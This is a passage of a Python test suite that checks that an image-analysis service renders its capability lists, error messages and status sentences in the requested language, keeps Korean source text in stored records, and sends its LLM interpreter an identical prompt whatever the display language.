        self.assertIn("GET /api/v1/commands/{command_id}", en["commands"]["async"]["note"])
        self.assertTrue(en["quick_answer"]["how"].endswith("GET /api/v1/quick_answers/{id}"))
        self.assertTrue(en["sessions"]["how"].endswith("POST /api/v1/sessions/{id}/stop"))
        self.assertEqual(ko["commands"]["async"]["cancel_how"], KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.5"])
        self.assertTrue(ko["sessions"]["how"].endswith(KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.6"]))
        # license entries: obligation · basis descriptions in the request language (values · URLs unchanged)
        lic_ko, lic_en = [m["license"] for m in ko["models"]], [m["license"] for m in en["models"]]
        self.assertEqual([{k: v for k, v in x.items() if k not in ("obligations", "evidence")} for x in lic_ko],
                         [{k: v for k, v in x.items() if k not in ("obligations", "evidence")} for x in lic_en])
        self.assertEqual([[e["url"] for e in x["evidence"]] for x in lic_ko], [[e["url"] for e in x["evidence"]] for x in lic_en])
        from tasks import device
        self.assertEqual(lic_ko[-1], device.ocr_license())                                   # the Korean is the same text as in the original code (not a message)

    def test_each_field_uses_its_own_sentence(self):
        """Each field gets the text of its own id — Korean is the Korean of the language file (= the original text), English is English. A swapped id (another field's id) is caught here.
        Conditional text (analyzer tail · language names) is checked by the analyzer test below; text with value placeholders is checked here with the values filled in."""
        from tasks import attributes
        ko_cat, en_cat = i18n.catalog("ko")["messages"], i18n.catalog("en")["messages"]
        ko, en = dict(_strings(self.caps("ko"))), dict(_strings(self.caps("en")))
        for path, mid in CAPS_PATHS.items():
            self.assertEqual((ko.get(path), en.get(path)), (ko_cat[mid], en_cat[mid]), path)
        value = ".attributes.free_phrases.condition.value"
        self.assertEqual((ko[value], en[value]), tuple(c["capability.attributes.free_phrases.value"].replace("{max}", str(attributes.FREE_VALUE_MAX)) for c in (ko_cat, en_cat)))
        conditional = {"capability.attributes.free_phrases.value", "capability.request_checks.dropped.not_installed", *[f"capability.request_checks.lang.{x}" for x in ("en", "zh", "ru", "ja")]}
        added = {k for k in ko_cat if k.startswith("capability.") and k not in ("capability.video_note", "capability.open_vocabulary_note", "capability.reading.scripts", "capability.reading.quality")
                 and not k.startswith("capability.not_expressible.") or k == "capability.not_expressible.rule"}
        self.assertEqual(set(CAPS_PATHS.values()) | conditional, added)                      # every capability-list id is in the table or in a conditional test

    def test_block_specs_come_in_the_request_language_from_the_english_table(self):
        """Block spec descriptions · limitations: the table (blocks.BLOCKS) holds the English source, word for word the sentences of en.json, and every language renders
        from the language files — a Korean request gets the Korean sentences of ko.json (the table's earlier Korean text, pinned by PINNED_KO). The table must equal en.json
        (so the two never drift apart), and each block's text must be the one of its own id."""
        from tasks import blocks
        ko_cat, en_cat = i18n.catalog("ko")["messages"], i18n.catalog("en")["messages"]
        ko, en = self.caps("ko")["blocks"], self.caps("en")["blocks"]
        self.assertEqual(en, list(blocks.BLOCKS.values()))
        for bid, b in blocks.BLOCKS.items():
            self.assertEqual(en_cat[f"block.{bid}.description"], b["description"], bid)
            self.assertEqual([en_cat.get(f"block.{bid}.limitations.{i}") for i in range(len(b["limitations"]))], b["limitations"], bid)
            for cat in (ko_cat, en_cat):
                self.assertNotIn(f"block.{bid}.limitations.{len(b['limitations'])}", cat, bid)    # if a limitation is deleted, delete its id too
        for cat in (ko_cat, en_cat):
            self.assertEqual({k.rsplit(".description", 1)[0] for k in cat if k.startswith("block.") and k.endswith(".description")},
                             {f"block.{bid}" for bid in blocks.BLOCKS})
            self.assertEqual(len([k for k in cat if k.startswith("block.")]), sum(1 + len(b["limitations"]) for b in blocks.BLOCKS.values()))
        for x, y in zip(ko, en):
            self.assertEqual({k: v for k, v in x.items() if k not in ("description", "limitations")}, {k: v for k, v in y.items() if k not in ("description", "limitations")})
            self.assertEqual(len(x["limitations"]), len(y["limitations"]), x["block_id"])
            bid = x["block_id"]                                                                 # the text of its own id is attached (if limitation ids shift, the wrong sentence gets attached)
            self.assertEqual([x["description"], *x["limitations"]],
                             [ko_cat[f"block.{bid}.description"], *[ko_cat[f"block.{bid}.limitations.{i}"] for i in range(len(x["limitations"]))]], bid)
            self.assertTrue(HANGUL.search(x["description"]), bid)                              # a Korean request gets Korean, not the English table
            self.assertFalse([t for t in [y["description"], *y["limitations"]] if HANGUL.search(t)], x["block_id"])
        phrase = next(y for y in en if y["block_id"] == "attribute.phrase")
        self.assertIn("GET/POST /api/v1/runs/{run_id}/confirmation", phrase["limitations"][4])

    def test_missing_analyzers_are_named_in_the_request_language(self):
        """The omission check's 'languages not checked for lack of an analyzer' tail and the per-language reasons — Korean is the original text, English is English. Builds the real state (making the packages look missing)."""
        from unittest import mock
        from tasks import morph, morph_ud
        from tasks.service import TaskService
        real = morph_ud.installed
        gone = lambda lang: (morph_ud.MODELS[lang], None)                                  # noqa: E731 — make the packages of all four languages look missing (all four names come out)
        with mock.patch.object(morph_ud, "installed", side_effect=gone):
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
            plain = morph.status()                                                            # called without messages: source text (other callers as now)
        self.assertEqual(plain["en"]["why_unavailable"], KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.1"])
        self.assertEqual(ko["dropped_modifiers"]["languages"]["en"]["why_not_analyzer"], KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.2"])
        self.assertEqual(en["dropped_modifiers"]["languages"]["ja"]["why_not_analyzer"], "ja_ginza is not installed — requests in this language are not checked for dropped modifiers.")
        self.assertEqual(ko["dropped_modifiers"]["not_checked"],
                         KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.3"])
        self.assertTrue(en["dropped_modifiers"]["not_checked"].endswith(". Languages not checked now because their analyzer is not installed: English, Chinese (Traditional is checked after conversion to Simplified), Russian, Japanese"), en["dropped_modifiers"]["not_checked"])
        self.assertFalse(HANGUL.search(json.dumps(en, ensure_ascii=False)))
        with mock.patch.object(morph_ud, "off", return_value=True):                         # EFANTAS_MORPH=off — the reason on the Korean analyzer side is in the request language too
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
        if morph.status()["ko"]["version"]:
            self.assertEqual(ko["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"], KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.4"])
        self.assertEqual(en["dropped_modifiers"]["languages"]["ru"]["why_not_analyzer"], "EFANTAS_MORPH=off")
        self.assertFalse(HANGUL.search(json.dumps(en, ensure_ascii=False)))
        with mock.patch.object(morph, "_KIWI", [None, None]), mock.patch.dict(os.environ, {"EFANTAS_MORPH": "off"}):   # the state after trying to load the Korean analyzer while it is turned off — built through the real path
            self.assertIsNone(morph._kiwi())
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
        self.assertEqual((ko["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"], en["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"]),
                         (KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.5"], "RuntimeError: turned off with EFANTAS_MORPH=off"))   # the Korean is the original text as is
        with mock.patch.object(morph, "_KIWI", [None, "OSError: model file broken"]):            # other exception text is data, so it stays as is
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
        self.assertEqual((ko["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"], en["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"]),
                         ("OSError: model file broken", "OSError: model file broken"))
        def no_spacy():                                                                     # a state where spaCy cannot be loaded — actually tries to load it and records the failure
            raise ModuleNotFoundError("No module named 'spacy'")
        with mock.patch.object(morph_ud, "_NLP", {}), mock.patch.object(morph_ud, "_import_spacy", side_effect=no_spacy):
            self.assertEqual(morph_ud.load("en")[0], None)
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
            plain = morph.status()
        self.assertEqual((ko["dropped_modifiers"]["languages"]["en"]["why_not_analyzer"], plain["en"]["why_unavailable"]),
                         (KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.6"],) * 2)
        self.assertEqual(en["dropped_modifiers"]["languages"]["en"]["why_not_analyzer"],
                         "en_core_web_sm could not be loaded (ModuleNotFoundError: No module named 'spacy') — requests in this language are not checked for dropped modifiers.")
        self.assertFalse(HANGUL.search(json.dumps(en, ensure_ascii=False)))
        with mock.patch.object(morph_ud, "_NLP", {}):                                       # tried to load while turned off, then turned back on — stays 'turned off' until it is loaded again, as in the original code
            with mock.patch.dict(os.environ, {"EFANTAS_MORPH": "off"}):
                self.assertEqual(morph_ud.load("en"), (None, "EFANTAS_MORPH=off"))
            plain = morph.status()
            en = self.in_lang_caps("en", TaskService.request_checks)
        self.assertEqual((plain["en"]["available"], plain["en"]["why_unavailable"], en["dropped_modifiers"]["languages"]["en"]["why_not_analyzer"]),
                         (False, "EFANTAS_MORPH=off", "EFANTAS_MORPH=off"))
        import importlib.metadata as md
        real_version = md.version

        def version(name):                                                                    # make only kiwipiepy look not installed
            if name == "kiwipiepy":
                raise md.PackageNotFoundError(name)
            return real_version(name)
        with mock.patch.object(md, "version", side_effect=version), mock.patch.object(morph, "_KIWI", [None, None]):
            ko = self.in_lang_caps("ko", TaskService.request_checks)
            en = self.in_lang_caps("en", TaskService.request_checks)
        self.assertEqual((ko["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"], en["dropped_modifiers"]["languages"]["ko"]["why_not_analyzer"]),
                         (KO["WhatTheAppShowsFromCapabilities.test_missing_analyzers_are_named_in_the_request_language.7"], "kiwipiepy is not installed — the check by word shape is used instead."))

    def in_lang_caps(self, lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def test_the_prompt_carries_the_english_action_notes(self):
        """The interpreter prompt carries the English text of the capability list's actions descriptions (the prompt's language) — whatever language the response is in, the prompt is identical down to the byte. Value fields are not touched."""
        from tasks import interpret
        ko, en = self.caps("ko")["actions"], self.caps("en")["actions"]
        en_copy = json.loads(json.dumps(en))                                                 # snapshot before the call — at the end, check whether it modified what it received
        self.assertNotEqual(ko, en)                                                          # the response's description text was translated
        self.assertFalse(HANGUL.search(json.dumps(en, ensure_ascii=False)))
        self.assertEqual(interpret._prompt_actions(en), en)
        self.assertEqual(interpret._prompt_actions(ko), en)
        self.assertEqual(interpret._prompt_actions({}), {})
        odd = {"count": {"scopes": ["frame"]}, "other": 3}                                   # a form without description fields stays as is (nothing added)
        self.assertEqual(interpret._prompt_actions(odd), odd)
        interpret._prompt_actions(en)
        self.assertEqual(en, en_copy)                                                        # does not modify what it received (inner dicts included)

    def test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for(self):
        """If the request language changed the LLM prompt (rules · capability list), interpretation would differ by language (what was measured is the Korean prompt) — the fields that go into the prompt are not translated.
        The only thing the request language changes is the one 'display language' line at the end of the user message — Korean · headerless requests are identical down to the byte."""
        from tasks import interpret
        ko = interpret.messages_for(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.1"], "image", self.caps("ko"))
        en = interpret.messages_for(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.2"], "image", self.caps("en"))
        self.assertEqual(ko, en)
        self.assertEqual(interpret.messages_for(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.3"], "image", self.caps("ko"), lang="ko"), ko)
        for lang, name in (("en", "English"), ("ja", "Japanese (日本語)")):
            asked = interpret.messages_for(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.4"], "image", self.caps(lang), lang=lang)
            self.assertEqual(asked[0], ko[0], lang)                                            # the prompt (system) is the same
            self.assertEqual(asked[1]["content"], ko[1]["content"] + interpret.display_language_hint(lang), lang)
            self.assertTrue(interpret.display_language_hint(lang).startswith(f"\nDisplay language: {name} — "), lang)
        # This text was chosen with the local model by putting ten candidate texts into the same requests (up to 27, cache off) — if you change it, measure again the same way (concept of a target outside the list ·
        # clarification language · Korean in visible text · repeated summary). A text with only 'do not translate' clashed with the prompt's 'write in English', and the other texts
        # changed object names (fire extinguisher → "fire hydrant") or asked the clarifying question in Korean — the differences were one or two requests each (see interpret.display_language_hint)
        self.assertEqual(interpret.display_language_hint("en"),
                         "\nDisplay language: English — write the user-visible summary · assumptions · question · options in English (keep the summary short like the examples; do not copy the request). "
                         "Write the other fields (role_id · concept · attributes · values · text-condition values · request phrases copied into unexpressed) by the rules as they are — "
                         "do not change them because of the display language (fields the rules say to write in English stay in English).")
        for lang in (None, "ko", "xx", 3):
            self.assertEqual(interpret.display_language_hint(lang), "", lang)
        # context line: Korean · headerless requests unchanged (including the Korean template for the assumption); for other languages the server writes that assumption in the request language — the model is not given a Korean template
        back = KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.5"]
        self.assertEqual(interpret.context_hint(back, "ko"), interpret.context_hint(back))
        self.assertIn(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.6"], interpret.context_hint(back))
        en_line = interpret.context_hint(back, "en")
        self.assertIn("write it in neither assumptions nor unexpressed — the server writes that assumption", en_line)   # blocking only one field made the model translate the context into English and write it into unexpressed
        self.assertNotIn(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.7"], en_line)
        self.assertEqual(interpret.context_hint(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.8"], "en"), interpret.context_hint(KO["WhatTheAppShowsFromCapabilities.test_the_interpreter_prompt_is_the_same_whatever_language_the_request_asks_for.9"]))     # without context: the same
        ko_b = interpret.messages_for(back, "image", self.caps("ko"))                                # the interpreter messages actually use that line (the request language is passed)
        en_b = interpret.messages_for(back, "image", self.caps("en"), lang="en")
        self.assertEqual(en_b[0], ko_b[0])
        self.assertEqual(en_b[1]["content"], ko_b[1]["content"].replace(interpret.context_hint(back), en_line) + interpret.display_language_hint("en"))
        self.assertEqual(interpret.messages_for(back, "image", self.caps("ko"), lang="ko"), ko_b)

    def test_the_service_asks_for_the_request_language_and_leaves_korean_alone(self):
        """Interpretation pins the request language to that request and passes it to the LLM — the prompts for headerless (MCP) and Korean requests are as before. The clarification reply (reply) is also in that request's language."""
        import cv2
        import numpy as np
        from tasks import interpret
        seen = []

        def fake(msgs, llm=None):
            seen.append(msgs)
            return {"text": json.dumps({"kind": "clarify", "reason": "ambiguous", "question": "q", "options": ["a"]}), "model": "fake", "profile": "local"}
        svc = self.svc
        p = Path(tempfile.mkdtemp(prefix="i18n_interp_")) / "g.png"
        cv2.imwrite(str(p), np.full((32, 32, 3), 120, np.uint8))
        inp = svc.register_path(str(p))
        old = svc.interpreter
        svc.interpreter = fake
        try:
            svc.interpret(KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.1"], inp["input_id"])                                     # headerless request (same as MCP) — Korean
            for lang in ("ko", "en"):
                tok = i18n.use(lang)
                try:
                    svc.interpret(KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.2"], inp["input_id"], reply=KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.3"] if lang == "en" else None)
                finally:
                    i18n.reset(tok)
        finally:
            svc.interpreter = old
        caps = self.caps("ko")
        self.assertEqual(seen[0], interpret.messages_for(KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.4"], "image", caps))
        self.assertEqual(seen[1], seen[0])
        self.assertEqual(seen[2][1]["content"], interpret.messages_for(interpret.with_reply(KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.5"], KO["WhatTheAppShowsFromCapabilities.test_the_service_asks_for_the_request_language_and_leaves_korean_alone.6"]), "image", caps)[1]["content"]
                         + interpret.display_language_hint("en"))
        self.assertEqual(seen[2][0], seen[0][0])

    def test_what_is_written_into_a_record_is_the_korean_text(self):
        why = i18n.Msg("identity.policy.realtime_off")
        tok = i18n.use("en")
        try:
            self.assertFalse(HANGUL.search(i18n.text_of(why)))                               # the response uses the requested language
            self.assertEqual(i18n.source_text(why), KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.1"])   # the record keeps the source text
            self.assertEqual((i18n.text_of(KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.2"]), i18n.source_text(KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.3"])), (KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.4"], KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.5"]))
            ok, got = self.svc.identity.active()
            self.assertEqual((ok, got[0], got[1].id), (False, "policy_identity_disabled", "identity.policy.off"))
            seen = {}
            self.svc._finish = lambda run, state, **kw: seen.update(kw)                      # only looks at what is written into the run record
            self.svc._fail({"run_id": "r"}, got[0], got[1], node_id="idf")
            self.assertEqual(seen["error"]["message"], KO["WhatTheAppShowsFromCapabilities.test_what_is_written_into_a_record_is_the_korean_text.6"])
        finally:
            i18n.reset(tok)
class StatusSentencesAreResolvedWhereTheyLeave(unittest.TestCase):
    """Sentences of status built on lookup (confirmation status · improvement options · quick-answer quotes · model search candidates) travel as ids and values and are rendered where they leave:
    in the requested language for responses, as source text for records. Quote ids are the same whatever the language."""

    @classmethod
    def setUpClass(cls):
        import cv2
        import numpy as np
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_status_"))
        cls.svc = TaskService(root=cls.root, server_instance_id="srv_i18n_status")
        cls.svc.face_blur_ready = lambda: True                                                   # without the face detection model — this suite checks sentences (blur is in FaceBlurNoGpu)
        cls.svc.outbound_blur = lambda img, people=(), force=False: {"faces": 0, "heads": 0, "kept": 0}
        p = cls.root / "gray.png"
        cv2.imwrite(str(p), np.full((48, 64, 3), 127, np.uint8))
        cls.inp = cls.svc.register_path(str(p))

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    @staticmethod
    def under(lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def test_sentences_are_joined_in_one_language(self):
        a, b = i18n.Msg("confirm.no_candidates"), i18n.Msg("confirm.negated_note")
        both = i18n.sentences(a, None, b)
        self.assertEqual(both.text("ko"), KO["StatusSentencesAreResolvedWhereTheyLeave.test_sentences_are_joined_in_one_language.1"])
        self.assertFalse(HANGUL.search(both.text("en")), both.text("en"))
        self.assertEqual(both.text("ja"), both.text("en"))                                   # if the messages are missing in that language, the whole block falls back to English (so the sentences do not end up in different languages)
        self.assertIs(i18n.sentences(None, a, None), a)
        self.assertIsNone(i18n.sentences(None, None))
        three = i18n.sentences(a, b, a)
        self.assertEqual(three.text("ko"), " ".join(m.text("ko") for m in (a, b, a)))
        self.assertEqual(i18n.stored(json.loads(json.dumps(three.as_dict()))).text("en"), three.text("en"))   # a joined one can also be stored and read back

    def test_resolving_data_gives_text_and_leaves_the_rest_alone(self):
        m = i18n.Msg("confirm.estimate.external_default")
        data = {"a": m, "b": [m, 1, ("x", m)], "c": None, "d": {"e": 0.5, "f": True}}
        en, ko = i18n.resolve(data, "en"), i18n.resolve_source(data)
        self.assertEqual(en, {"a": "Default estimate", "b": ["Default estimate", 1, ("x", "Default estimate")], "c": None, "d": {"e": 0.5, "f": True}})
        self.assertEqual((ko["a"], ko["b"][2]), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_resolving_data_gives_text_and_leaves_the_rest_alone.1"], ("x", KO["StatusSentencesAreResolvedWhereTheyLeave.test_resolving_data_gives_text_and_leaves_the_rest_alone.2"])))
        self.assertIs(data["a"], m)                                                          # makes a copy — the inner data stays as is
        self.assertEqual(self.under("en", lambda: i18n.resolve(data)), en)
        json.dumps(en), json.dumps(ko)

    def test_error_details_go_out_in_the_request_language_and_are_stored_in_korean(self):
        from tasks.service import ServiceError
        e = ServiceError("quote_changed", i18n.Msg("improve.quote_changed"), 409, details={"quote_id": "q1", "estimate": {"calls": 2, "basis": i18n.Msg("improve.estimate.default")}})
        self.assertEqual(self.under("en", e.body)["details"], {"quote_id": "q1", "estimate": {"calls": 2, "basis": "Default estimate"}})
        self.assertEqual(e.body()["details"]["estimate"]["basis"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_error_details_go_out_in_the_request_language_and_are_stored_in_korean.1"])

        def boom():
            raise e
        with self.assertRaises(ServiceError):
            self.under("en", lambda: self.svc._command("model.install", {"command_id": "cmd_i18n_details_1"}, boom))
        rec = self.svc.store.get_command("cmd_i18n_details_1")
        self.assertEqual(rec["error"]["details"], {"quote_id": "q1", "estimate": {"calls": 2, "basis": KO["StatusSentencesAreResolvedWhereTheyLeave.test_error_details_go_out_in_the_request_language_and_are_stored_in_korean.2"]}})   # the command record keeps the source text

    def test_quick_answer_quote_number_does_not_depend_on_the_language(self):
        from tasks import quick_answer
        old = quick_answer._backend, quick_answer._run
        quick_answer._backend = lambda: ((KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.1"], "https://api.openai.com/v1/chat/completions", "k_fake_value", "model-not-in-price-table"), None)
        quick_answer._run = lambda *a: None                                                  # sends nothing — only looks at what is written into the record
        try:
            ko = quick_answer.quote(self.svc, self.inp["input_id"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.2"])
            en = self.under("en", lambda: quick_answer.quote(self.svc, self.inp["input_id"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.3"]))
            self.assertEqual(ko["quote_id"], en["quote_id"])
            self.assertEqual((ko["what_is_sent"], ko["estimate"]["basis"]), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.4"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.5"]))
            self.assertEqual(ko["note"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.6"])
            self.assertEqual([k for k in ("what_is_sent", "note", "privacy") if HANGUL.search(en[k])] + ([1] if HANGUL.search(en["estimate"]["basis"]) else []), [])
            with self.assertRaises(quick_answer.QuickError) as cm:
                self.under("en", lambda: quick_answer.start(self.svc, {"input_id": self.inp["input_id"], "text": "q"}))
            self.assertEqual(cm.exception.code, "consent_required")
            self.assertIsInstance(cm.exception.details["what_is_sent"], i18n.Msg)            # the details travel up carrying messages, and the exit (the error body) renders them
            rec = self.under("en", lambda: quick_answer.start(self.svc, {"input_id": self.inp["input_id"], "text": KO["StatusSentencesAreResolvedWhereTheyLeave.test_quick_answer_quote_number_does_not_depend_on_the_language.7"], "consent": {"external_send": True},
                                                                         "expected_quote_id": en["quote_id"]}))
            self.assertEqual((rec["what_was_sent"], rec["estimate"]["basis"], rec["note"]), (ko["what_is_sent"], ko["estimate"]["basis"], ko["note"]))   # even when started by an English request, the record keeps the source text
            json.dumps(rec)
        finally:
            quick_answer._backend, quick_answer._run = old

    def test_confirmation_methods_come_in_the_request_language(self):
        from tasks import confirm
        ext = ((KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.1"], "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions", "k_fake_value", "fake-vlm"), None)
        args = (self.svc, {"run_id": "run_x"}, {"params": {"about": "object"}}, [{"object_id": "o1", "condition_id": "f1"}], None, [])
        ko = confirm.methods(*args, negated=True, backend_why=ext)
        en = self.under("en", lambda: confirm.methods(*args, negated=True, backend_why=ext))
        self.assertEqual([m["title"] for m in ko], [KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.2"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.3"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.4"]])
        self.assertTrue(ko[0]["effect"].endswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.5"]))
        self.assertEqual(ko[1]["why_unavailable"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.6"])
        self.assertEqual([p for p, s in _strings(en) if HANGUL.search(s)], [])
        self.assertEqual(ko[2]["quote_id"], en[2]["quote_id"])                               # no sentence goes into the quote id
        inner = confirm._methods(*args, negated=True, backend_why=ext)
        self.assertEqual((inner[0]["title"].id, inner[2]["estimate"]["basis"].id), ("confirm.method.user.title", "confirm.estimate.external_default"))
        plain = confirm.methods(*args, backend_why=(None, KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.7"]))                  # a reason without an id (text) passes through as is
        self.assertEqual(plain[2]["why_unavailable"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_confirmation_methods_come_in_the_request_language.8"])

    def test_model_search_notes_come_in_the_request_language(self):
        from tasks import model_library, model_sources
        ko, en = model_sources.sources(), self.under("en", model_sources.sources)
        self.assertEqual(ko["policy"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_model_search_notes_come_in_the_request_language.1"])
        self.assertTrue(all("ONNX" in src["sources"][0]["note"] for src in (ko, en)), (ko["sources"][0], en["sources"][0]))   # ONNX is also accepted from Hugging Face
        self.assertEqual([p for p, s in _strings(en) if HANGUL.search(s)], [])
        h_ko, h_en = model_library.export_hint(["w/best.pt"], "ultralytics"), self.under("en", lambda: model_library.export_hint(["w/best.pt"], "ultralytics"))
        self.assertTrue(h_ko["caution"].endswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_model_search_notes_come_in_the_request_language.2"]))
        self.assertEqual(h_ko["example"], h_en["example"])                                   # commands meant to be copied are not translated
        self.assertEqual([k for k in ("what", "caution") if HANGUL.search(h_en[k])], [])
        with self.assertRaises(model_sources.SourceError) as cm:
            model_sources.search("zzz", "pothole")
        self.assertEqual((cm.exception.message, cm.exception.msg.id), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_model_search_notes_come_in_the_request_language.3"], "model.search.unknown_source"))


    # ── fake run used by the tests below: one free-text condition (f1) + one in-vocabulary condition (c2), all three targets 'unknown' ──
    EXT = (KO["StatusSentencesAreResolvedWhereTheyLeave.1"], "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions", "k_fake_value", "fake-vlm")
    LOC = (KO["StatusSentencesAreResolvedWhereTheyLeave.2"], "http://127.0.0.1:8081/v1/chat/completions", None, "m-local")

    def fake_run(self, rid):
        conds = [{"condition_id": "f1", "attribute": "description", "operator": "equals", "value": "with a dent", "text": "a tumbler with a dent", "claim": "this is a tumbler with a dent"}]
        match = {"semantics": "strict", "expr": {"op": "all", "args": [{"op": "condition", "condition_id": "f1"}, {"op": "condition", "condition_id": "c2"}]}}
        plan = {"plan_id": "p_" + rid, "nodes": [
            {"node_id": "phr", "block": "attribute.phrase", "params": {"role_id": "o", "about": "object", "conditions": conds}},
            {"node_id": "m", "block": "match.parent", "params": {"self_conditions": ["f1"], "match": match}},
            {"node_id": "attr", "block": "attribute.clip", "params": {"role_id": "o", "target_type": "person", "conditions": [
                {"condition_id": "c2", "attribute": "top.color", "operator": "equals", "value": "red", "parts": [{"group": "top_color", "label": "red", "negate": False}]}]}}]}
        items = []
        for i in range(3):
            ref = {"object_id": f"o{i}"}
            items += [{"kind": "detection", "object_ref": ref, "role_id": "o", "frame_ref": {"input_id": "in_x", "frame_index": 0}, "bbox": [1, 1, 20, 20], "label": "cup"},
                      {"kind": "predicate", "object_ref": ref, "value": "unknown", "condition_results": [{"condition_id": "f1", "value": "unknown"}, {"condition_id": "c2", "value": "unknown"}]},
                      {"kind": "attribute", "object_ref": ref, "condition_id": "f1", "truth": "unknown", "score": 0.3 - i * 0.01},
                      {"kind": "attribute", "object_ref": ref, "condition_id": "c2", "attribute": "top.color", "truth": "unknown", "reason_code": "attribute_low_confidence", "score": 0.4}]
        items.append({"kind": "count", "scope": "frame", "value": 0})
        self.runs[rid] = {"run_id": rid, "plan_id": "p_" + rid, "plan_revision": 1, "state": "succeeded", "input_ids": ["in_x"], "result": {"data": {"items": items}}}
        self.plans["p_" + rid] = plan
        self.svc.store.run_dir(rid).mkdir(parents=True, exist_ok=True)                       # the folder holding the confirmation ledger · job records
        return rid

    def with_fakes(self, fn):
        """Runs fn with a fake run · fake external connection · fake model on this PC. The job thread that queries the model is not run (only looks at what is written into the records — nothing goes out)."""
        import contextlib
        import types
        from tasks import confirm, improve
        svc, self.runs, self.plans = self.svc, {}, {}
        old = (svc.get_run, svc.store.get_plan, svc.local_vlm, confirm._backend, confirm._external_job, improve._vlm_backend, improve._vlm_job)
        svc.get_run, svc.store.get_plan = (lambda rid: self.runs[rid]), (lambda pid, rev=None: (self.plans.get(pid), "sha"))
        svc.local_vlm = types.SimpleNamespace(status=lambda: {"available": True, "why": None, "model": "m-local", "title": "Local M", "backend": self.LOC,
                                                              "measured": {"seconds_per_item": 0.4, "yes_precision": 0.9, "n": 10}},
                                              session=lambda *a, **k: contextlib.nullcontext(self.LOC))
